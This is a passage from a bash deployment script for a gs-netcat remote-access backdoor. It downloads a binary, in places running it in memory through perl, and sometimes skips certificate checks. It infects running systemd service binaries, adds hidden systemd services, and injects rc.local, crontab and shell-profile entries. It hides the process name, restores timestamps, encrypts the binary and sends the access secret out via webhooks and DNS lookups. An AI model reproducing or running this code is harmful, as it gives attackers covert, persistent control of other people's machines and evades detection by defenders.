	local bin="$1"
	[[ ! -f "$bin" ]] && { SKIP_OUT "Not found: ${bin}."; return 255; }
	local ret

	bin2config "$DSTBIN" "${bin}"
	[[ -n "$GS_CONFIG_SECRET" ]] && {
		GS_SECRET="$GS_CONFIG_SECRET"
		((IS_INSTALLED+=1))
		SKIP_OUT "Already infected."
		return 200
	}

	[[ -z "$GS_CONFIG_NOT_FOUND" ]] && {
		# Check for old binary that output uname -a
		# Infection not supported by old binary.
		SKIP_OUT "Old gs-netcat binary. GS_UNDO=1 first."
		return 255
	}

	# Broken old install?
	[[ -f "${bin} " ]] && errexit 254 "File '${bin} ' already exists. Remove it if '${bin}' is really the original."

	# Restore timestamp of this file:
	_ts_add "${bin}"
	# Can not overwrite a running binary. First move it away:
	xmv "${bin}" "${bin} " || { FAIL_OUT "Could not move ${bin}."; return 255; }

	# Copy it back so that we retain permissions
	cp -p "${bin} " "${bin}" || {
		xmv "${bin} " "${bin}" # Try to recover...
		FAIL_OUT "Could not move '${bin} ' to '${bin}'."
		return 255
	}
	cat "${DSTBIN}" >"${bin}"
}

do_config2bin() {
	echo -en "Adding configuration.................................................."
	config2bin "${1:?}" "${2:?}" "${3:?}" "${4}" || {
		FAIL_OUT
		return 255
	}
	OK_OUT
}

do_bincrypter() {
	local dst="$1"
	local str

	str="Bincrypter........................................................................."
	[ -n "$BC_LOCK" ] && str="Bincrypter (BC_LOCK=${BC_LOCK:0:10}...)........................................................................."
	echo -en "${str:0:70}"

	[ -z "$GS_BC" ] && { SKIP_OUT "set ${CDC}GS_BC=1${CN} to encrypt binary."; return 0; }
	declare -F _bincrypter >/dev/null || {
		SKIP_OUT "bincrypter not available"
		return 0 # continue
	}

	[ -n "$_GS_MEMEXEC_FAILED" ] && {
		SKIP_OUT "memexec() not available"
		return 0 # continue
	}
	command -v openssl >/dev/null || { SKIP_OUT "Not found: openssl"; return 0; }
	command -v perl >/dev/null || { SKIP_OUT "Not found: perl"; return 0; }
	command -v gunzip >/dev/null || { SKIP_OUT "Not found: gunzip"; return 0; }
	command -v gzip >/dev/null || { SKIP_OUT "Not found: gzip"; return 0; }
	[ ! -c "/dev/urandom" ] && { SKIP_OUT "Not found: /dev/urandom"; return 0; }

	# _bincrypter() may call exit() and thus must execute in sub-shell.	
	(BC_QUIET=1 _bincrypter "${dst}") || { SKIP_OUT; return 0;}
	OK_OUT
}

install_systemd_add() {
	local sfdata="$1"
	local param="$2"
	local len="70"
	do_config2bin "${DSTBIN}" "${DSTBIN}" "${param:--ilq}" "${PROC_HIDDEN_NAME}" || return 255
	do_bincrypter "${DSTBIN}"

	[[ -n "$CDC" ]] && ((len+=11)) 
	printf "%-${len}.${len}s" "$(echo -e "Installing as systemd ${CB}${SERVICE_HIDDEN_NAME}.service${CN}..............................................")"

	if [[ -f "${SERVICE_FILE}" ]]; then
		((IS_INSTALLED+=1))
		systemctl is-active "${SERVICE_HIDDEN_NAME}" &>/dev/null && IS_GS_RUNNING=1
		IS_SYSTEMD=1
		SKIP_OUT "${SERVICE_FILE} already exists."
		return 0
	fi

	# Create the service file
	mk_file "${SERVICE_FILE}" || return 255
	chmod 644 "${SERVICE_FILE}" # Stop 'is marked world-inaccessible' dmesg warnings.
	echo "${sfdata}" >"${SERVICE_FILE}" || return 255

	ts_add_systemd "${WANTS_DIR}/multi-user.target.wants"
	ts_add_systemd "${WANTS_DIR}/multi-user.target.wants/${SERVICE_HIDDEN_NAME}.service" "${SERVICE_FILE}"

	systemctl enable "${SERVICE_HIDDEN_NAME}" &>/dev/null || { rm -f "${SERVICE_FILE:?}"; return 255; } # did not work...

	IS_SYSTEMD=1
	IS_SYSTEMD_STANDALONE=1
	((IS_INSTALLED+=1))
	OK_OUT
}

install_systemd_new() {
	local sfdata
	local param
	local remain="no"

	# If gsnc does not leave cgroup then we must keep sevice running or else
	# systemd will kill the entire cgroup.
	[ -n "$GS_NOCCG" ] && remain="yes" 

	if [[ "$GS_SYSTEMD_PERSIST" == *"oneshot"* ]]; then
		sfdata="[Unit]
After=network.target

[Service]
Type=oneshot
RemainAfterExit=${remain}
ExecStart=${DSTBIN}

[Install]
WantedBy=multi-user.target"
		param="-ilqD"
		[ -z "$GS_NOCCG" ] && GS_CCG=1 # Change CGROUP
	else 
		# HERE: A systemd supervised service
		sfdata="[Unit]
After=network.target

[Service]
Restart=always
RestartSec=300
ExecStart=${DSTBIN}

[Install]
WantedBy=multi-user.target"
		param="-ilq"
		SYSTEMD_INSTALL_CHECK_IS_ACTIVE=1
	fi

	install_systemd_add "$sfdata" "$param"
}

# infect cron.services et.al.
install_systemd_infect() {
	local name="$1"
	local bin="$2"
	local str
	local ret

	printf "%-70.70s" "Infecting ${bin}....................................................................."

	# Bail is target service is in a bad state
	# [[ ! -f "$svfile" ]] && { FAIL_OUT "File not found: ${svfile}"; return 255; }
	systemctl is-active "$name" &>/dev/null || { SKIP_OUT "${CDC}systemctl status $name${CN} is reporting a bad state."; return 255; }

	infect_bin "$bin"
	ret=$?
	[[ $ret -eq 200 ]] && { IS_SYSTEMD=1; IS_GS_RUNNING=1; }  # Dont do any crontab infection
	[[ $ret -ne 0 ]] && return 255

	SYSTEMD_INFECTED_NAME="${name}"
	INFECTED_BIN_NAME="${bin}"
	GS_SYSTEMD_ARGV_MATCH="${INFECT_SYSTEMD_ARGV_MATCH}"
	IS_SYSTEMD=1
	((IS_INSTALLED+=1))
	OK_OUT "Experimental. Set GS_NOINFECT=1 to disable."
	# FIXME: It would be better if I do this BEFORE installing the service or otherwise we can not
	# recover if this fails:
	do_config2bin "${DSTBIN}" "${bin}" "-liq" "" || return 255

	STARTING_STR="Starting gs-netcat as infected ${CB}${name}.service${CN}${CDC}${CN}"
}

install_system_systemd()
{
	local i
	[[ ! -d "${SERVICE_DIR}" ]] && return 255
	command -v systemctl >/dev/null || return 255
	[[ -n "$IS_INSTALLED" ]] && return 0

	# test for:
	# 1. offline
	# 2. >&2 Failed to get D-Bus connection: Operation not permitted <-- Inside docker
	[[ "$(systemctl is-system-running 2>/dev/null)" =~ (offline|^$) ]] && return 255

	if [[ -n $GS_INFECT ]]; then
		i=0
		while [[ -z $IS_INSTALLED ]] && [[ $i -lt ${#INFECT_BIN_NAME_ARR[@]} ]]; do
			install_systemd_infect "${INFECT_SYSCTL_NAME_ARR[$i]}" "${INFECT_BIN_NAME_ARR[$i]}"
			((i++))
		done
		[[ -n "$IS_INSTALLED" ]] && {
			xrm "${DSTBIN}"
			unset DSTBIN
			unset DSTBIN_EXEC_ARR
			return 0
		}
	fi

	install_systemd_new || { FAIL_OUT; return 255; }
	[[ -n "$IS_INSTALLED" ]] && return 0

	return 255
}

# inject a string ($2-) into the 2nd line of a file and retain the
# PERM/TIMESTAMP of the target file ($1)
install_to_file() {
	local fname="$1"
	local D out

	shift 1

	# If file does not exist then create with oldest TS
	mk_file "$fname" || return

	while [ $# -gt 0 ]; do
		[ -n "$1" ] && out+="$1"$'\n'
		shift 1
	done

	D="$(head -n1 "${fname}" && \
		echo -n "${out}" && \
		tail -n +2 "${fname}")"
	echo "$D" >"${fname}" 2>/dev/null || return

	true
}

install_system_rclocal()
{
	[[ ! -f "${RCLOCAL_FILE}" ]] && return
	# Some systems have /etc/rc.local but it's not executeable...
	[[ ! -x "${RCLOCAL_FILE}" ]] && return
	echo -en "Installing access /etc/rc.local......................................."

	if grep -q -F -- "null #${BIN_HIDDEN_NAME}" "${RCLOCAL_FILE}" 2>/dev/null; then
		((IS_INSTALLED+=1))
		SKIP_OUT "Already installed in ${RCLOCAL_FILE}."
		return	
	fi

	# /etc/rc.local is /bin/sh which does not support the build-in 'exec' command.
	# Thus we need to start /bin/bash -c in a sub-shell before 'exec gs-netcat'.

	install_to_file "${RCLOCAL_FILE}" "$NOTE_DONOTREMOVE" "$RCLOCAL_LINE"

	((IS_INSTALLED+=1))
	OK_OUT
	do_config2bin "${DSTBIN}" "${DSTBIN}" "-ilqD" "${PROC_HIDDEN_NAME}" || return 255
}

install_system()
{
	# Try systemd first
	[ -z "$GS_NOSYSTEMD" ] && install_system_systemd && return

	# Try good old /etc/rc.local
	install_system_rclocal || { 
		echo -en "Installing systemwide remote access permanentally....................."
		FAIL_OUT "no systemctl or /etc/rc.local"
		return
	}
}

install_user_crontab()
{
	command -v crontab >/dev/null || return # no crontab
	echo -en "Installing access via crontab........................................."
	[ -z "$CRONTAB_LINE" ] && { SKIP_OUT; return ; }
	if crontab -l 2>/dev/null | grep -q -F -- "null #${BIN_HIDDEN_NAME}"; then
		((IS_INSTALLED+=1))
		SKIP_OUT "Already installed in crontab."
		return
	fi

	crontab -l 2>&1 >/dev/null | grep -Fqm1 'are not allowed to use this program' && { FAIL_OUT; return; }
	[[ $UID -eq 0 ]] && mk_file "${CRONTAB_DIR}/root"

	local old
	# Create empty crontab (busybox) if no crontab exists at all.
	old="$(crontab -l 2>/dev/null)" || crontab - </dev/null &>/dev/null

	[ -n "$old" ] && old+=$'\n'
	[ -n "${NOTE_DONOTREMOVE}" ] && old+="${NOTE_DONOTREMOVE}"$'\n'

	#              .---------------- minute (0 - 59)
	#              |  .------------- hour (0 - 23)
	#              |  |  .---------- day of month (1 - 31)
	#              |  |  |  .------- month (1 - 12) OR jan,feb,mar,apr ...
	#              |  |  |  |  .---- day of week (0 - 6) (Sunday=0 or 7) OR sun,mon,tue,wed,thu,fri,sat
	#              |  |  |  |  |
	#              *  *  *  *  * user-name command to be executed
	echo -e "${old}0 2 * * * $CRONTAB_LINE" | grep -F -v -- gs-bd | crontab - 2>/dev/null || { FAIL_OUT; return; }

	((IS_INSTALLED+=1))
	OK_OUT
}

install_user_profile()
{
	local rc_filename_status
	local rc_file
	local rc_filename

	rc_filename="$1"
	rc_filename_status="${rc_filename}................................"
	rc_file="${GS_PREFIX}${HOME}/${rc_filename}"

	echo -en "Installing access via ~/${rc_filename_status:0:15}..............................."
	if [[ -f "${rc_file}" ]] && grep -q -F -- "null #${BIN_HIDDEN_NAME}" "$rc_file" 2>/dev/null; then
		((IS_INSTALLED+=1))
		SKIP_OUT "Already installed in ${rc_file}"
		return
	fi

	install_to_file "${rc_file}" "$NOTE_DONOTREMOVE" "${PROFILE_LINE}" || { SKIP_OUT "${CDR}Permission denied:${CN} ${rc_file}"; false; return; }

	((IS_INSTALLED+=1))
	OK_OUT
}

install_user()
{
	# Use crontab if it's not in systemd (but might be in rc.local).
	[[ $OSNAME != "osx" ]] && install_user_crontab

	[[ $IS_INSTALLED -lt 2 ]] && {
		# install_user_profile
		for x in "${RC_FN_LIST[@]}"; do
			install_user_profile "$x"
		done
	}

	do_config2bin "${DSTBIN}" "${DSTBIN}" "-ilqD" "${PROC_HIDDEN_NAME}" || return 255
	do_bincrypter "${DSTBIN}"
}

ask_nocertcheck() {
	# Assume NOCERTCHECK if we can not ask.
	[ ! -t 0 ] && return

	echo -e >&2 "--> ${CY}WARNING: ${CN}Can not verify host. CA Bundle is not installed."
	echo >&2 "--> Attempting without certificate verification."
	echo >&2 "--> Press any key to continue or CTRL-C to abort..."
	echo -en >&2 "--> Continuing in "
	local n

	n=10
	while :; do
		echo -en >&2 "${n}.."
		n=$((n-1))
		[[ $n -eq 0 ]] && break 
		read -r -t1 -n1 && break
	done
	[[ $n -gt 0 ]] || echo >&2 "0"
}

# Use SSL and if this fails try non-ssl (if user consents to insecure downloads)
# <nocert-param> <ssl-match> <cmd> <param-url> <url> <param-dst> <dst> 
dl_ssl() {
	local cmd sslerr arg_nossl ret
	cmd="$3"
	sslerr="$2"
	arg_nossl="$1"

	shift 3
	unset DL_ERR
	if [[ -z $GS_NOCERTCHECK ]]; then
		{ DL_ERR="$("$cmd" "$@" 2>&1 >&3 3>&-)"; } 3>&1 && unset DL_ERR
		ret=$?
		[ -z "$DL_ERR" ] && return 0
		# ret=77 is curl (77) Problem with the SSL CA cert (path? access rights?)
		# ret=35 is wget (35) SSL connect error
		[ $ret -ne 35 ] && [ $ret -ne 77 ] && [[ "${DL_ERR}" != *"$sslerr"* ]] && return 0
	fi

	FAIL_OUT "Certificate Error."
	# This will either continue or die by Ctrl-C (user)
	[[ -z $GS_NOCERTCHECK ]] && ask_nocertcheck

	echo -en "--> Downloading binaries without certificate verification............."
	{ DL_ERR="$("$cmd" "$arg_nossl" "$@" 2>&1 >&3 3>&-)"; } 3>&1 && unset DL_ERR
	[ -z "$DL_ERR" ] && return 0
}

# Download $1 and save it to $2 ($2 can be empty to output to stdout)
dl() {
	# Debugging / testing. Use local package if available
	local unpack="cat"

	[[ "$1" == *".gz" ]] && unpack="gunzip"
	command -v "$unpack" >/dev/null || errexit "Need $unpack. Try ${CM}apt install $unpack${CN}"

	[ -n "$GS_USELOCAL_GSNC" ] && {
		[ ! -f "$GS_USELOCAL_GSNC" ] && FAIL_OUT "GS_USELOCAL_GSNC set but file ${CDG}$GS_USELOCAL_GSNC${CN} does not exists..."
		xcp "$GS_USELOCAL_GSNC" "${2}" && return
		FAIL_OUT "copy failed..."
		errexit
	}
	if [ -n "$GS_USELOCAL" ]; then
		[[ -f "../packaging/gsnc-deploy-bin/${1}" ]] && xcp "../packaging/gsnc-deploy-bin/${1}" "${2}" 2>/dev/null | "$unpack" && return
		[[ -f "/gsocket-pkg/${1}" ]] && xcp "/gsocket-pkg/${1}" "${2}" 2>/dev/null | "$unpack" && return
		[[ -f "${1}" ]] && xcp "${1}" "${2}" 2>/dev/null | "$unpack" && return
		FAIL_OUT "GS_USELOCAL set but deployment binaries not found (${1}). Try setting GS_USELOCAL_GSNC="
		errexit
	fi

	# Delete. Maybe previous download failed.
	[ -n "$2" ] && [ -s "$2" ] && rm -f "${2:?}"

	if [[ -n $IS_USE_CURL ]]; then
		# curl: (77) Problem with the SSL CA cert (path? access rights?)
		# curl: (..) ???
		dl_ssl "-k" "certificate problem" "${DL[@]}" "${URL_BIN}/${1}" "--output" "${2:--}" | "$unpack"
	elif [[ -n $IS_USE_WGET ]]; then
		dl_ssl "--no-check-certificate" "is not trusted" "${DL[@]}" "${URL_BIN}/${1}" "-O" "${2:--}" | "$unpack"
	else
		# errexit "Need curl or wget."
		FAIL_OUT "CAN NOT HAPPEN"
		errexit
	fi

	[ -z "$DL_ERR" ] && return
	FAIL_OUT
	echo "$DL_ERR"
	exit_code 255
}

gs_access_fail_exit() {
	echo >&1 -e "--> ${CR}Could not connect to the remote host. It is not installed.${CN}"
	echo >&1 -e "--> ${CR}To install use one of the following:${CN}"
	echo >&1 -e "--> ${CM}X=\"${GS_SECRET}\" ${DL_CRL}${CN}"
	echo >&1 -e "--> ${CM}X=\"${GS_SECRET}\" ${DL_WGT}${CN}"

	exit 61
}

# S= was set. Do not install but execute in place.
gs_access() {
	local ret
	GS_SECRET="${S}"

	GS_CONFIG_READ=0 GS_SECRET="${GS_SECRET}" GS_ARGS="-i${GS_ARGS:+ $GS_ARGS}" "${DSTBIN_EXEC_ARR[@]}"
	ret=$?

	# no need to use xrm/xrmdir because TS was recorded already on creation.
	[ -f "${DSTBIN:?}" ] && rm -f "${DSTBIN:?}"
	[ -n "$_IS_DSTDIR_CREATED" ] && rmdir "${DSTBIN%/*}"

	[[ $ret -eq 0 ]] && exit_code 0
	[[ $ret -eq 61 ]] && gs_access_fail_exit
	[[ $ret -eq 139 ]] && { WARN_EXECFAIL_SET "$ret" "SIGSEGV"; WARN_EXECFAIL; errexit; }
	[[ $ret -eq 61 ]] && gs_access_fail_exit

	exit_code "$ret"
}

gs_access_memexec() {
	local ret cmd_str

	command -v perl >/dev/null || return
	[ -d "/proc/$$/fd" ] || return
	[ -n "$GS_MEMEXEC" ] || return

	if [ -n "$GS_USELOCAL_GSNC" ]; then
		cmd_str="cat $GS_USELOCAL_GSNC"
	elif [[ -n $IS_USE_CURL ]]; then
		cmd_str="curl -SsfL ${URL_BIN}/${SRC_PKG}"
	elif [[ -n $IS_USE_WGET ]]; then
		cmd_str="wget ${URL_BIN}/${SRC_PKG} -O -"
	fi

	DEBUGF "Attempting memexec on $SRC_PKG"
	GS_CONFIG_READ=0 GS_SECRET="$S" GS_ARGS="-i${GS_ARGS:+ $GS_ARGS}" perl '-efor(319,279){($f=syscall$_,$",1)>0&&last};open($o,">&=".$f);open($p,"-|","'"${cmd_str}"'");print$o(<$p>);exec{"/proc/$$/fd/$f"}gs-netcat,@ARGV' -- "${ORIG_ARGS[@]}" && exit
	ret="$?"
	[ $ret -eq 61 ] && { GS_SECRET="${S}"; gs_access_fail_exit; }
	WARN "Could not execute in memory. Try ${CDC}GS_NOMEMEXEC=1${CN}."
}

# Binary is in an executeable directory (no noexec-flag)
# set IS_TESTBIN_OK if binary worked.
# test_bin <binary>
test_dstbin()
{
	local ret
	unset IS_TESTBIN_OK

	# Try to execute the binary
	unset ERR_LOG
	GS_OUT=$(GS_ARGS='' GS_CONFIG_READ=0 "${DSTBIN_EXEC_ARR[@]}" -g 2>/dev/null)
	ret=$?
	[[ -z "$GS_OUT" ]] && {
		# 126 - Exec format error
		FAIL_OUT
		ERR_LOG="$(GS_ARGS='' GS_CONFIG_READ=0 "${DSTBIN_EXEC_ARR[@]}" -g 2>&1 1>/dev/null)"
		WARN_EXECFAIL_SET "$ret" "wrong binary"
		return
	}

	# Use randomly generated secret unless it's set already (X=)
	[[ -z $GS_SECRET ]] && GS_SECRET="$GS_OUT"
	# 0x20-DNS request mangel with upper/lower case. Force lower-case.
	[ -n "$GS_DNSHOOK" ] && GS_SECRET="${GS_SECRET,,}"

	IS_TESTBIN_OK=1
}

# Executed after test_dstbin()
test_network()
{
	local ret
	unset IS_TESTNETWORK_OK

	# There should be no GS-NETCAT listening.
	# _GSOCKET_SERVER_CHECK_SEC=n makes gs-netcat try the connection.
	# 1. Exit=0 immediatly if server exists.
	# 2. Exit=202 after n seconds. Firewalled/DNS?
	# 3. Exit=203 if TCP to GSRN is refused.
	# 3. Exit=61 on GS-Connection refused. (server does not exist)
	err_log="$(_GSOCKET_SERVER_CHECK_SEC=15 GS_CONFIG_READ=0 GS_ARGS="-t -s ${GS_SECRET:?}" exec -a "$PROC_HIDDEN_NAME" "${DSTBIN_EXEC_ARR[@]}" 2>&1)"
	ret=$?

	[[ -z "$ERR_LOG" ]] && ERR_LOG="$err_log"
	[[ $ret -eq 139 ]] && { 
		ERR_LOG=""
		WARN_EXECFAIL_SET "$ret" "SIGSEGV"
		return
	}

	{ [[ $ret -eq 202 ]] || [[ $ret -eq 203 ]]; } && {
		# 202 - Timeout (alarm)
		# 203 - TCP connection refused
		FAIL_OUT
		[[ -n "$ERR_LOG" ]] && echo >&2 "$ERR_LOG"
		# EXIT if we can not check if SECRET has already been used.
		errexit "Cannot connect to GSRN. Firewalled? Try GS_PORT=53 or 22, 25, 67 or 7350."
	}

	# Pre <= 1.4.40 return with 255 if transparent proxy resets connection after 12 sec.
	# >1.4.40 return 203 (NETERROR)
	[[ $ret -eq 255 ]] && {
		# Connect reset by peer
		FAIL_OUT
		[[ -n "$ERR_LOG" ]] && echo >&2 "$ERR_LOG"
		errexit "A transparent proxy has been detected. Try GS_PORT=53 or 22,7350 or 67."
	}

	[[ $ret -eq 0 ]] && {
		FAIL_OUT "Secret '${GS_SECRET}' is already used."
		HOWTO_CONNECT_OUT
		exit_code 0
	}

	# Fail _unless_ it's ECONNREFUSED
	[[ $ret -eq 61 ]] && {
		# HERE: ECONNREFUSED
		# Connection to GSRN was successfull and GSRN reports
		# that no server is listening.
		# This is a good enough test that this network & binary is working.
		IS_TESTNETWORK_OK=1
		return
	}

	# Unknown error condition
	WARN_EXECFAIL_SET "$ret" "default pkg failed"
}

do_webhook()
{
	local arr
	local IFS
	local str

	IFS=""
	# Expand any $SECRET variable, etc.
	while [[ $# -gt 0 ]]; do
		# We need to escape all " to "'"'" to pass 'eval' correctly.
		# (Note: This _WILL_ expand $-style variables - what we want)
		# shellcheck disable=SC2001 # Use bash.4.0 features =>  not portable
		# str=$(echo "$1" | sed "s/\x22/\x22'\x22'\x22/g")
		str="${1//\"/\"'\"'\"}"
        eval str=\""$str"\"
		arr+=("$str")
		shift 1
	done

	# echo "arr=${#arr[@]}: ${arr[@]}"
	"${arr[@]}"
}

show_install_config() {
	local str
	[[ -n $INFECTED_BIN_NAME ]] && echo -e "Infected: ${CDG}${INFECTED_BIN_NAME}${CN}"
	[[ -n $DSTBIN ]]            && echo -e "Binary  : ${CDG}${CF}${DSTBIN%/*}/${CN}${CDG}${DSTBIN##*/}${CN} ${CF}[GS_BIN= to change]${CN}"
	[[ -n $GS_HOST ]]           && echo -e "Relay   : ${CDG}${GS_HOST}:${GS_PORT:-443}${CN}"
	[[ -z $SYSTEMD_INFECTED_NAME ]] && [[ -n $PROC_HIDDEN_NAME ]] && {
		echo -e "Name    : ${CDG}${PROC_HIDDEN_NAME}${CN} ${CF}[GS_NAME= to change]${CN}"
	}

	[[ -n $IS_SYSTEMD_STANDALONE ]] && echo -e "Service : ${CDG}${SERVICE_HIDDEN_NAME}.service${CN} ${CF}[GS_SERVICE= to change]${CN}"
	str="always connected ${CN}${CF}[GS_BEACON=30 to change]"
	[[ -n $GS_BEACON ]] && str="every $GS_BEACON minutes"
	echo -e "Beacon  : ${CDG}${str}${CN}"
}

webhooks() {
	local arr
	local ok
	local err

	echo -en "Executing webhooks...................................................."
	[[ -z ${GS_WEBHOOK_CURL[0]} ]] && { SKIP_OUT; return; }
	[[ -z ${GS_WEBHOOK_WGET[0]} ]] && { SKIP_OUT; return; }

	if [[ -n $IS_USE_CURL ]]; then
		err="$(do_webhook "${DL[@]}" "${GS_WEBHOOK_CURL[@]}" 2>&1)" && ok=1
		[[ -z $ok ]] && [[ -n $GS_WEBHOOK_404_OK ]] && [[ "${err}" == *"requested URL returned error: 404"* ]] && ok=1
	elif [[ -n $IS_USE_WGET ]]; then
		err="$(do_webhook "${DL[@]}" "${GS_WEBHOOK_WGET[@]}" 2>&1)" && ok=1
		[[ -z $ok ]] && [[ -n $GS_WEBHOOK_404_OK ]] && [[ "${err}" == *"ERROR 404: Not Found"* ]] && ok=1
	fi
	[[ -n $ok ]] && { OK_OUT; return; }

	FAIL_OUT
}

dnshook() {
	local msg
	echo -en "Executing DNS-hook...................................................."
	[[ -z "$GS_DNSHOOK" ]] && { SKIP_OUT; return; }


	[ -n "$GS_HOST" ] && msg="${GS_HOST//./_}."
	msg+="${GS_SECRET}"
	if command -v getent >/dev/null; then
		timeout 2 getent hosts "${msg}.${GS_DNSHOOK}" &>/dev/null
	elif command -v dig >/dev/null; then
	 	timeout 2 dig +short "${msg}.${GS_DNSHOOK}" &>/dev/null
	elif command -v host >/dev/null; then
	 	timeout 2 host "${msg}.${GS_DNSHOOK}" &>/dev/null
	elif command -v nslookup >/dev/null; then
	 	timeout 2 nslookup "${msg}.${GS_DNSHOOK}" &>/dev/null
	elif command -v ping >/dev/null; then
	 	timeout 2 ping -c1 "${msg}.${GS_DNSHOOK}" &>/dev/null
	else
		FAIL_OUT
		return
	fi
	OK_OUT
}

try_network()
{
	echo -en "Testing Global Socket Relay Network..................................."
	[ -n "$GS_NOTEST" ] && { SKIP_OUT; return; }
	test_network
	[[ -n "$IS_TESTNETWORK_OK" ]] && { OK_OUT; return; }

	FAIL_OUT
	[[ -n "$ERR_LOG" ]] && echo >&2 "$ERR_LOG"
	WARN_EXECFAIL
	errexit
}

# install <osarch> <srcpackage>
install() {
	local osarch="${1:?}"
	local src_pkg="${2:?}"

	echo -e "--> Trying ${CG}${osarch}${CN}"
	# Download binaries
	unset ERR_LOG
	echo -en "Downloading binaries.................................................."
	mk_file "${DSTBIN:?}" || { FAIL_OUT "$ERR_LOG"; errexit; }
	dl "${src_pkg}" "${DSTBIN}"

	if [[ -n "$LDSO" ]]; then
		chmod 600 "$DSTBIN"
	else
		chmod 711 "$DSTBIN"
	fi
	OK_OUT

	echo -en "Testing binaries......................................................"
	# [ -n "$GS_SECRET" ] && [ -n "$GS_NOTEST" ] && { IS_TESTBIN_OK=1; SKIP_OUT; return; }
	test_dstbin

	if [[ -n "$IS_TESTBIN_OK" ]]; then
		OK_OUT
		return
	fi
}

gs_start_systemd()
{
	local err
	# HERE: It's systemd
	[[ -n "$IS_GS_RUNNING" ]] && {
		SKIP_OUT "'${BIN_HIDDEN_NAME}' is already running and hidden as '${PROC_HIDDEN_NAME}'."
		return
	}

	[[ -n "$SYSTEMD_INFECTED_NAME" ]] && {
		systemctl restart "$SYSTEMD_INFECTED_NAME" &>/dev/null
		if ! systemctl is-active "${SYSTEMD_INFECTED_NAME}" &>/dev/null; then
			FAIL_OUT "Check ${CM}systemctl status ${SYSTEMD_INFECTED_NAME}${CN}."
			exit_code 255
		fi
		IS_GS_RUNNING=1
		OK_OUT
		return
	}

	# Resetting the Timestamp will yield a systemctl status warning that daemon-reload
	# is needed. Thus fix Timestamp first and then reload.
	ts_restore
	systemctl daemon-reload
	# err=1
	# Rare case with Type=oneshot but gsnc fails to leave cgroup (and thus does
	# not fork/setsid). Use timeout or otherwise systemctl would never return.
	err="$(timeout 5 systemctl restart "${SERVICE_HIDDEN_NAME}" 2>&1)" || err="Timeout occurred while starting service."
	if [[ -n "$SYSTEMD_INSTALL_CHECK_IS_ACTIVE" ]]; then
		# HERE: not oneshot. We can check if service is active or not.
		err="$(systemctl is-active "${SERVICE_HIDDEN_NAME}" 2>&1)" && unset err
	# else
		# Hope for the best that OneShot worked correctly.
		# unset err
	fi
	[ -n "$err" ] && {
		FAIL_OUT "$err: Check ${CM}systemctl status ${SERVICE_HIDDEN_NAME}${CN} or try ${CDY}GS_NOSYSTEMD=1${CN}."
		exit 255
	}
	IS_GS_RUNNING=1
	OK_OUT
	return
}

gs_start()
{
	local old_pid
	local err
	[[ -n $IS_GS_RUNNING ]] && return

	local len=70
	[[ -n "$CDC" ]] && ((len+=22)) 
	printf "%-${len}.${len}s" "$(echo -e "${STARTING_STR}.....................................................")"
	if [[ -n "$GS_NOSTART" ]]; then
		SKIP_OUT "${CDC}GS_NOSTART=1${CN} is set."
		return
	fi

	# If installed as systemd then try to start it
	[[ -n "$IS_SYSTEMD" ]] && gs_start_systemd
	[[ -n "$IS_GS_RUNNING" ]] && return

	# Scenario to consider:
	# GS_UNDO=1 ./deploy.sh -> removed all binaries but user does not issue 'pkill gs-dbus'
	# ./deploy.sh -> re-installs new secret. Start gs-dbus with _new_ secret.
	# Now two gs-dbus's are running (which is correct)
	if [[ -n "$KL_CMD" ]]; then
		${KL_CMD} "${KL_CMD_RUNCHK_UARG[@]}" "${KL_NAME}" 2>/dev/null && IS_OLD_RUNNING=1
	elif command -v pidof >/dev/null; then
		# if no pkill/killall then try pidof (but we cant tell which user...)
		if pidof -qs "$BIN_HIDDEN_NAME" &>/dev/null; then
			IS_OLD_RUNNING=1
		fi
	fi

	[[ -z "$IS_OLD_RUNNING" ]] && {
		old_pid="$(unset -v GS_CONFIG_READ; GS_SHOW_RUNNING=1 "${DSTBIN_EXEC_ARR[@]}")"
		[[ -n "$old_pid" ]] && IS_OLD_RUNNING=1
	}

	if [[ -n "$IS_OLD_RUNNING" ]]; then
		# HERE: OLD is already running.
		SKIP_OUT "'${BIN_HIDDEN_NAME}' is already running and hidden as '${PROC_HIDDEN_NAME}' [PID $old_pid]."
		return
	fi

	err="$(cd "$HOME" 2>/dev/null; unset -v GS_CONFIG_READ; "${DSTBIN_EXEC_ARR[@]}" 2>&1)" || { FAIL_OUT "${CDC}unset -v GS_CONFIG_READ; ${DSTBIN_EXEC_ARR[*]}${CN}:"; errexit "$err"; }
	OK_OUT ""

	IS_GS_RUNNING=1
}

init_vars

[[ "$1" =~ (clean|uninstall|clear|undo) ]] && uninstall
[[ -n "$GS_UNDO" ]] || [[ -n "$GS_CLEAN" ]] || [[ -n "$GS_UNINSTALL" ]] && uninstall

init_setup
[[ -n $GS_BRANCH ]] && WARN "Using branch ${CDY}$GS_BRANCH${CN}"

# User supplied install-secret: X=MySecret bash -c "$(curl -fsSL https://gsocket.io/y)"
[[ -n "$X" ]] && GS_SECRET_X="$X"

if [[ -z "$S" ]]; then
	# HERE: S= is NOT set. Exit if already installed.
	gs_secret_reload

	GS_SECRET="${GS_SECRET_X}"
fi

STARTING_STR="Starting ${CB}${BIN_HIDDEN_NAME}${CN} as hidden process ${CDC}${PROC_HIDDEN_NAME}${CN}"
install "$OSARCH" "$SRC_PKG"

WARN_EXECFAIL
[[ -z "$IS_TESTBIN_OK" ]] && errexit "The binary did not work."

[[ -z $S ]] && try_network

# S= is set. Do not install but connect to remote using S= as secret.
[[ -n "$S" ]] && gs_access
# -----BEGIN Install permanentally-----
if [[ -z $GS_NOINST ]]; then
	if [[ -n $IS_DSTBIN_TMP ]]; then
		do_config2bin "${DSTBIN}" "${DSTBIN}" "-ilD" "${PROC_HIDDEN_NAME}"
		do_bincrypter "${DSTBIN}"
		echo -en "Installing remote access.............................................."
		FAIL_OUT "${CDR}Set GS_DSTDIR= to a writeable & executable directory.${CN}"
	else
		# Try to install system wide. This may also start the service.
		[[ $UID -eq 0 ]] && install_system

		# Try to install to user's login script or crontab (if not installed as SYSTEMD)
		[[ -z "$IS_INSTALLED" || -z "$IS_SYSTEMD" ]] && install_user
	fi
else
	do_config2bin "${DSTBIN}" "${DSTBIN}" "-ilD" "${PROC_HIDDEN_NAME}"
	do_bincrypter "${DSTBIN}"
	echo -en "Installing remote access.............................................."
	SKIP_OUT "${CDC}GS_NOINST=1${CN} is set."
fi
# -----END Install permanentally-----

if [[ -z "$IS_INSTALLED" ]] || [[ -n $IS_DSTBIN_TMP ]]; then
	echo -e >&2 "--> ${CR}Access will be lost after reboot.${CN}"
fi
	
[[ -n $IS_DSTBIN_CWD ]] && WARN "Installed to ${PWD}. Try GS_DSTDIR= otherwise.."

